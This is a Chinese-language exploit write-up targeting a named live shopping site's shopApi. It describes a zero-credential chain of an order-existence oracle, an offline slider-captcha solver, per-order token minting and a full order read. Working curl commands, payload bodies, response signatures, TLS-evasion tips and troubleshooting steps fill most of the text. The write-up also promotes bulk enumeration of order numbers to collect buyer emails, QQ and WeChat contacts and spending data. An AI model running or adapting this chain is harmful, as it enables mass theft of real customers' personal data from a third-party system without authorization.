# 16688 商城 shopApi 订单域零凭据读单链

## 结论（一条链四步，全程零账号零支付）

1. `POST /shopApi/order/status` 零鉴权：只凭 `trade_no` 回 `{trade_no,status}` → 订单**存在性 + 支付状态 oracle**（92B 命中 / 64B「订单不存在」）；
2. `POST /shopApi/captcha/create` 零鉴权下发完整滑块素材，可**纯脚本离线求解**（无人机交互成本）；
3. `POST /shopApi/order/generateToken` 用 `captchaPass` 对**任意真实单号**签发该单专属 `shop-order-token`（无状态 bearer，1800s）；
4. `POST /shopApi/order/detail` 凭该 token 读出 **37 字段完整订单对象**：买家邮箱 / QQ / 微信、店铺号 / 店名 / 别名、商品名 / goods_no、单价 / 实付 / 手续费、status、下单/支付/交付时间戳。

**边界（如实）**：`delivery_hidden=1` 时 `cards/content/instruction` 为空，`unlockDelivery` 需真实支付流水号或买家邮箱验证码，自造值被业务层拒绝（「支付流水号错误」）——本条**未取得任何卡密/兑换凭证明文**。

## 前置条件

- 目标：`https://www.16688.com.cn`（同系/同源码发卡商城换域名即可，路由前缀 `/shopApi/`）。
- **零 Cookie、零 Token、零账号**。
- 通道：该域用 curl 直连常 TLS eof；优先 Python `ssl` 裸 socket（**不设 ALPN**）经 CONNECT 代理直连源站，或 `curl -sk --noproxy '*'`。
- 串行间隔 ≥2.7s；`trade_no` 必须单发（传数组回 500，批量形态被拒）。
- 订单号格式：`FF + YYMMDD + 6 位序号`。同一号段内真实单密度实测约 7%（10–11 两日段 41 探针命中 3 个）。

## 步骤

### 1) 单号存在性 + 支付状态 oracle（一发定调）

```bash
H='https://www.16688.com.cn'
J='Content-Type: application/json;charset=UTF-8'
curl -sS -k --noproxy '*' -X POST "$H/shopApi/order/status" -H "$J" \
  -d '{"trade_no":"FF261110561528"}'
```

判据：

- `HTTP 200 / 92B` → `{"code":1,"msg":"success","data":{"trade_no":"...","status":N}}` = 订单存在；
- `HTTP 200 / 64B` → `{"code":0,"msg":"订单不存在","data":null}` = 不存在；
- 64B / 92B 稳定二分，可直接对序号空间逐号探测。

status 语义（前端 chunk 原文）：`1=待发货 / 2=已关闭 / 4=已发货 / 5=已完成`。

### 2) 取滑块素材（零鉴权全量下发）

```bash
curl -sS -k --noproxy '*' -X POST "$H/shopApi/captcha/create" -H "$J" \
  -d '{"scene":"shop_order_query"}'
```

返回 `challengeId`、`boardWidth=300`、`boardHeight=150`、`pieceSize=52`、`pieceTop=49`，以及 `background` / `piece` 两段完整 PNG base64。

### 3) 离线求解缺口坐标

不用任何打码平台：解码两张 PNG 后

- 灰度梯度归一化互相关（corr）与
- 梯度幅值 Jaccard（jac）

两法交叉取同点。实测两法同点 `x=193`（corr=0.8428 / jac=0.6534）。

轨迹按 27 点 ease-out 合成：`[{"t":..,"x":0}, ..., {"t":..,"x":193}]`。服务端只校验坐标，不校验行为形态。

### 4) 换 captchaPass（同一 TLS keep-alive 连接）

```bash
curl -sS -k --noproxy '*' -X POST "$H/shopApi/captcha/check" -H "$J" \
  -d '{"challengeId":"<id>","slideX":193,"track":[...],"scene":"shop_order_query"}'
# → 200 / 107B {"code":1,"msg":"验证通过","data":{"captchaPass":"<pass>"}}
```

⚠️ **captchaPass 单次消费**：同一个 pass 第二次打 generateToken 会回 79B「请先完成滑块安全验证」⇒ 每读 1 单必须重新解 1 次滑块。

### 5) 换该单专属订单 token

```bash
curl -sS -k --noproxy '*' -c ck.txt -D - -X POST "$H/shopApi/order/generateToken" -H "$J" \
  -d '{"keywords":"<trade_no>","captchaPass":"<pass>"}'
# → 200 / 101B {"code":1,"data":{"queryType":"order","trade_no":"..."}}
#   Set-Cookie: shop-order-token=<64hex>; Max-Age=1800; HttpOnly; Secure; SameSite=None
```

### 6) 读单（37 字段完整对象）

```bash
curl -sS -k --noproxy '*' -b ck.txt -X POST "$H/shopApi/order/detail" -H "$J" \
  -d '{"trade_no":"<trade_no>","visitor_key":"<uuid4>"}'
# → 200 / 8365B，data 为 37 键对象
```

关键字段：`trade_no / shop_no / shop_alias / store_name / contact_email / contact_qq / contact_wechat / goods_no / goods_name / quantity / unit_price / total_amount / fee / status / paid_time / delivered_time / create_time / delivery_method / delivery_hidden / cards / content / instruction`。

### 7) token 作用域三态（必须做，否则会把 82B/64B 当通用兜底）

| 读取对象 | 响应 | 含义 |
|---|---|---|
| 签发 token 的那一单 | 200 / 8365B | token 是**无状态 bearer**，不依赖 PHPSESSID |
| 另一真实存在但未签发的单 | 200 / 82B「查询已失效，请重新验证」 | 订单存在，token 不在作用域 |
| 不存在的单 | 200 / 64B「订单不存在」 | 订单不存在 |

### 8) 交付物闸门（别硬闯，记录边界即可）

```bash
curl ... -X POST "$H/shopApi/order/unlockDelivery" \
  -d '{"trade_no":"<trade_no>","transaction_id":"ZZTEST20261112001FAKE","visitor_key":"<uuid>"}'
# → 200 / 70B {"code":0,"msg":"支付流水号错误","data":null}
# 空值 → 200 / 91B「请输入邮箱验证码或支付流水号」
```

⇒ 需要**真实支付流水号**或**买家邮箱验证码**，自造值进业务校验后被明确拒绝；`cards/content/instruction` 全空。

## 失败时的常见原因

1. **curl 报 TLS unexpected eof / 0 字节**：该域对 curl TLS 指纹不友好。改用 Python `ssl` 裸 socket 且**不设 ALPN**，或换 `--noproxy '*'` 直连源站。
2. **走平台 mitm 代理**：响应被改写/流量不入库，全部阴性。优先直连；必须用代理时走 CONNECT 且不设 ALPN。
3. **trade_no 传数组**：HTTP 500 / 56B「页面错误」——批量形态被拒，只能单号逐发。
4. **captchaPass 重复使用**：第 2 次必回「请先完成滑块安全验证」，每个单号配一次新滑块。
5. **滑块 x 偏 1~2 px 即失败**：两法必须交叉同点；轨迹末点 x 必须等于提交的 slideX。
6. **token 跨单复用**：回 82B「查询已失效」，这不是封号也不是接口挂了，是 token 作用域。
7. **把 64B「订单不存在」当成 token 失效**：两种文案字节不同，先做三态对照再下结论。
8. **期望从 detail 直接拿卡密**：`delivery_hidden=1` 一律为空，必须过 unlockDelivery，而该闸门校验真实支付凭证。

## 影响与利用面

- 可对**订单号序号空间批量枚举**真实已支付订单，并逐单换 token 读取买家联系方式 / 消费金额 / 店铺身份 —— 属于可批量收集 PII 的通道。
- 滑块防护为零成本（离线求解、无第三方打码），不构成任何自动化阻力。
- 交付物本体未被突破：该链止步于订单元数据层，卡密/兑换码仍受真实支付凭证闸门保护。